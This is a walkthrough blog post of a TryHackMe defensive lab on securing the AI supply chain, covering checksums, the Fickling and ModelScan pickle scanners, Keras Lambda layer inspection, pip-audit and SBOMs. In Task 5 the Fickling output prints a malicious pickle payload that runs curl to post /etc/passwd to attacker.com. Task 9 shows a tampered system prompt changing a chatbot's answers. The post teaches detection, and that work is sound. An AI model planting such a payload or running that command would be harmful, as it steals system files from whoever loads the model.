---
title: "TryHackMe Securing the AI Supply Chain: Scan, Verify, Audit"
date: 2026-12-07T20:17:00+05:30
lastmod: 2026-12-07T20:17:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-securingaisc/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - AI Supply Chain Security
  - AI Security
  - pickle
  - Fickling
  - ModelScan
  - SBOM
  - pip-audit
  - MLSecOps

draft: false
description: "TryHackMe Securing the AI Supply Chain walkthrough: verify checksums, scan pickles with Fickling and ModelScan, find a Keras Lambda layer, audit deps."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Securing the AI Supply Chain |![Securing the AI Supply Chain room icon](https://cdn-images.tryhackme.com/room-icons/69650d18bb3fe8c456972924-1775819485413)|

Securing the AI Supply Chain is the defensive half of TryHackMe's AI Supply Chain Security module (AI Security path). In [Supply Chain Attack Vectors](/post/thm-room-supplychain-attack-vectors/) you pulled apart a breach at TryTrainMe: a backdoored pickle, a poisoned requirements file and a tampered prompt template. This room promotes you to Security Engineer and asks you to build "SupplySecLab", a gate that every model, package and prompt has to pass before it reaches production. If you have not done the theory room, [Understanding AI Supply Chains](/post/thm-room-understanding-ai-supplychains/) is the starting point.

It is a medium walkthrough with ten tasks. There is a Linux VM with the scanners preinstalled (`analyst` / `analyst123`, given in the room), plus three AI agents that stream fake "telemetry" for a model load, a model inspection and a customer-service bot. I ran the VM side over SSH with the room's own credentials, and drove the agents in the browser. Everything below is from the solve.

## Task 2: Kill pickle execution at the format level

The root cause from the previous room is pickle's `__reduce__`: loading a pickle can call any function. Two fixes:

- **SafeTensors**, the format Hugging Face built to replace pickle for weights. It is a JSON header plus raw tensor bytes, so there is nothing executable to encode.
- For files you still have to load with PyTorch, `torch.load(..., weights_only=True)`. The parameter the question wants is **weights_only=True**; it restricts the unpickler to tensor reconstruction, so a pickle that tries to import `os` raises instead of running. It is the default from PyTorch 2.6.

The room is honest about the limits. Converting a pickle to SafeTensors means loading the pickle once, which is exactly when a payload would fire. A file named `.safetensors` can still contain pickle bytes (CVE-2023-6730 hit Hugging Face's SFConvertBot that way). And safe serialisation does nothing about code that lives in the model architecture, which is Task 6.

## Task 3: Checksums and the model acquisition framework

The room's five-gate intake framework starts with **Quarantine**: pull the artefact into an isolated staging area, then do source verification, the integrity check, scanning, and finally approve or reject. The same gates apply to LoRA adapters and to anything that came out of a third-party conversion or merge service.

The practical part is a SHA-256 comparison. The lab has three models and a `checksums.json`:

```bash
  # expected values published with the models
cat /opt/supply-chain/models/checksums.json
{
  "product_recommender.safetensors": "c59f50869015d4569412ddf6a56723fa3fafe9e81353fd31c710c6f993dfd83b",
  "model_review_v2.pkl": "b7c4d2e8f1a3b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0",
  "product_recommender.pkl": "e4e71a435d614cbdc55b03a3024a011fa0b2da0193490dfa2b3bb309d37c5765"
}

  # what is actually on disk
cd /opt/supply-chain/models
sha256sum product_recommender.safetensors model_review_v2.pkl product_recommender.pkl
c59f50869015d4569412ddf6a56723fa3fafe9e81353fd31c710c6f993dfd83b  product_recommender.safetensors
58ebc2e4ef8267e797a2aaa7821a5974e84cac2bb5fc5722064bcd3f1d9340db  model_review_v2.pkl
e4e71a435d614cbdc55b03a3024a011fa0b2da0193490dfa2b3bb309d37c5765  product_recommender.pkl
```

Two hashes match and one does not: **model_review_v2.pkl** was changed after its checksum was published. It is also 81 bytes, which is very small for a "model". Keep that file in mind, because it comes back in Task 5.

## Task 4: What a malicious load looks like in telemetry

The first agent replays the event stream from loading the tampered model. A clean load is five events: session start, load begin, a file read, load complete with a real class (`SentimentModel`), session stop. The bad one adds an `IMPORT os` flagged DANGEROUS, two CRITICAL `SYSTEM CALL` lines (a curl that tries to post `/etc/passwd` to an external host), and then finishes with `object_type:` **int** instead of a model, because the return value of `os.system` is what the pickle actually rebuilds.

The useful detail for anyone building this for real: the stream comes from loading the model in a sandboxed subprocess with `sys.addaudithook()` (Python 3.8+) or a custom `Unpickler.find_class()` that logs every module the pickle asks for. If you send the agent a query it answers normally, so without the telemetry you would not notice anything.

## Task 5: Fickling and ModelScan before anything loads

Scanning catches the payload without loading the file. **Fickling** is the Trail of Bits tool for static pickle analysis. It decompiles the opcodes back into Python:

```bash
fickling /opt/supply-chain/models/model_review_v2.pkl
from os import system
_var0 = system('curl http://attacker.com/exfil -d @/etc/passwd')
result0 = _var0

  # the clean pickle is just a dict
fickling /opt/supply-chain/models/product_recommender.pkl
result0 = {'weights': {'layer1': [0.1, 0.2, 0.3], 'layer2': [0.4, 0.5]}, 'metadata': {'author': 'verified-ml-team', 'version': '1.0.0'}}

fickling --check-safety -p /opt/supply-chain/models/model_review_v2.pkl
`from os import system` is suspicious and indicative of an overtly malicious pickle file
Variable `_var0` is assigned value `system(...)` but unused afterward; this is suspicious and indicative of a malicious pickle file
Warning: Fickling detected that the pickle file may be unsafe.
```

`--check-safety` with no `-p` writes the result to `safety_results.json` and prints nothing, and on the clean model it prints nothing even with `-p`. In both cases the empty output looks the same, so remember the flag.

Protect AI's ModelScan covers more formats and grades its findings. An `os.system` call comes back as **CRITICAL**:

```bash
modelscan -p /opt/supply-chain/models/model_review_v2.pkl
--- Summary ---
Total Issues: 1
Total Issues By Severity:
    - LOW: 0
    - MEDIUM: 0
    - HIGH: 0
    - CRITICAL: 1
--- CRITICAL ---
Unsafe operator found:
  - Severity: CRITICAL
  - Description: Use of unsafe operator 'system' from module 'os'
  - Source: /opt/supply-chain/models/model_review_v2.pkl

modelscan -p /opt/supply-chain/models/product_recommender.safetensors
--- Summary ---
 No issues found!
```

ModelScan prints a pile of TensorFlow CUDA warnings first because the VM has no GPU. I filtered from `--- Summary ---` down (`sed -n '/Summary/,$p'`) to skip them.

{{< ad >}}

## Task 6: Code hidden in the architecture

Keras Lambda layers wrap an arbitrary Python function, and that function runs on every prediction, not at load. That means it gets past checksums (if the attacker published the checksum), past pickle scanners, and past a SafeTensors conversion, because the logic is in the architecture and not in the serialisation.

The second agent's telemetry shows the inspection of the candidate model. The clean baseline is InputLayer, Flatten, Dense, Dense: four layers, zero suspicious. The candidate reports **5** layers, and the extra one is a Lambda flagged SUSPICIOUS.

## Task 7: Reading the Lambda layer statically

Back on the VM. ModelScan has a dedicated `H5LambdaDetectScan`, and it rates the finding MEDIUM, not CRITICAL, because Lambda layers have legitimate uses:

```bash
modelscan -p /opt/supply-chain/models/image_classifier_v2.h5
--- MEDIUM ---
Unsafe operator found:
  - Severity: MEDIUM
  - Description: Use of unsafe operator 'Lambda' from module 'Keras'
  - Source: /opt/supply-chain/models/image_classifier_v2.h5
```

The room's `inspect_h5_model.py` walks the HDF5 structure with `h5py`, so nothing is deserialised or executed. Comparing the two models:

```bash
python3 /opt/supply-chain/tools/inspect_h5_model.py /opt/supply-chain/models/image_classifier.h5
  Total layers: 4
  [OK]      InputLayer           input_layer
  [OK]      Flatten              flatten
  [OK]      Dense                dense
  [OK]      Dense                dense_1
  RESULT: All layers are standard. No suspicious layers detected.

python3 /opt/supply-chain/tools/inspect_h5_model.py /opt/supply-chain/models/image_classifier_v2.h5
  Total layers: 5
  [OK]      InputLayer           input_layer_1
  [OK]      Flatten              flatten_1
  [OK]      Dense                dense_2
  [OK]      Dense                dense_3
  [WARNING] Lambda               manipulate_output (function: manipulate_output)
  RESULT: 1 layer(s) require review
    - Lambda (manipulate_output): Can contain arbitrary Python code that executes at inference time
```

The suspicious layer is **manipulate_output**. Here the name gives it away. A real attacker would call it something like `normalize_output`, so treat any Lambda or custom layer in a model you did not build as something to review, whatever it is named.

## Task 8: Pinning, pip-audit and an SBOM with Syft

For dependencies, the recommended practice is **Version pinning** (`numpy==1.24.3`, not bare `numpy`). The next step up is a lockfile with hashes (`pip-compile --generate-hashes`, `poetry lock`), which stops a same-version swap on PyPI as well. For internal packages, a private index set as `index-url` (public PyPI only as `extra-index-url`) takes away the dependency confusion vector.

The tool that checks dependencies against vulnerability databases is **pip-audit**. The sample project pins everything, but to old versions:

```bash
cat /opt/supply-chain/project/requirements.txt
torch==2.1.0
transformers==4.35.0
numpy==1.24.3
Pillow==9.2.0
safetensors==0.4.0
accelerate==0.24.0

pip-audit -r /opt/supply-chain/project/requirements.txt
Found 37 known vulnerabilities in 3 packages
Name         Version ID               Fix Versions
------------ ------- ---------------- ------------
torch        2.1.0   PYSEC-2025-41    2.6.0
transformers 4.35.0  PYSEC-2023-301   4.36.0
pillow       9.2.0   CVE-2023-4863    10.0.1
  # ...trimmed; three distinct packages: torch, transformers, pillow
```

The room tells you to count distinct packages rather than CVEs, and that is right: the total will grow as new advisories land (it already includes 2025 and 2026 entries), while "torch, transformers, pillow" will stay the same. There is a `tools/prep-pip-audit.sh` that points pip at a local cache in case the scan hangs offline. I did not need it.

For the SBOM, the OWASP format with a security focus is **CycloneDX** (SPDX is the Linux Foundation one, focused on licences). Syft generates it:

```bash
syft /opt/supply-chain/project/ --exclude './venv/**' -o cyclonedx-json > /tmp/sbom.json
syft /opt/supply-chain/project/ --exclude './venv/**' -o table
NAME          VERSION  TYPE
accelerate    0.24.0   python
numpy         1.24.3   python
pillow        9.2.0    python
safetensors   0.4.0    python
torch         2.1.0    python
transformers  4.35.0   python
```

Syft logs an `i/o timeout` while checking for its own update, because the VM is offline. It does not affect the scan.

## Task 9: The system prompt is a supply chain artefact too

When you consume a model over an API there is no file to hash or scan, so every gate changes. You check the provider's posture in place of source verification. For integrity, you establish a **behavioural baseline**: a fixed prompt battery run on a schedule, tracking accuracy, format, refusal rate and latency, so you notice when the provider quietly swaps the model behind the same endpoint. Then you run a sandboxed evaluation before promotion. The artefact you do control is the prompt, so **system prompts** need to be version-controlled and reviewed like code.

The hands-on part compares two deployments of the same TryTrainMe chatbot. Config A uses an internally governed prompt: 30-day replacement for defective products, support@trytrainme.com, and it refuses the account-access question. Config B, the agent here, uses a prompt copied from a public template repository. I sent it the same two questions:

![Config B agent answering as TryTrainML with a 60-day full refund policy and naming the support team and IT department as having access to customer account data](/img/thm-securingaisc/01-config-b-agent.png)

It identifies the provider as **TryTrainML**, not TryTrainMe. It offers 60 days and a full refund instead of 30 days and a replacement, and gives a different support address and phone number. On the access question it doesn't refuse: it describes which internal teams can reach customer account data. The model and the endpoint are the same as Config A. Only the source of the prompt changed.

## Two takeaways

1. **Each layer only covers its own failure.** The tampered pickle failed its checksum and both scanners. The Lambda model would get past a checksum (if the attacker published it) and past a pickle scan, and only showed up in an architecture inspection. The pinned requirements file still had 37 known vulnerabilities. Run every gate, because passing one says nothing about the others.
2. **Use the static tool before anything loads the file.** Fickling, ModelScan and the h5py inspector all read structure without executing it. Telemetry from audit hooks is a good second line, but by then the payload has already run. Read first, load later, and load in a sandbox.

Room solved 100%: 10 tasks, 15 answers.
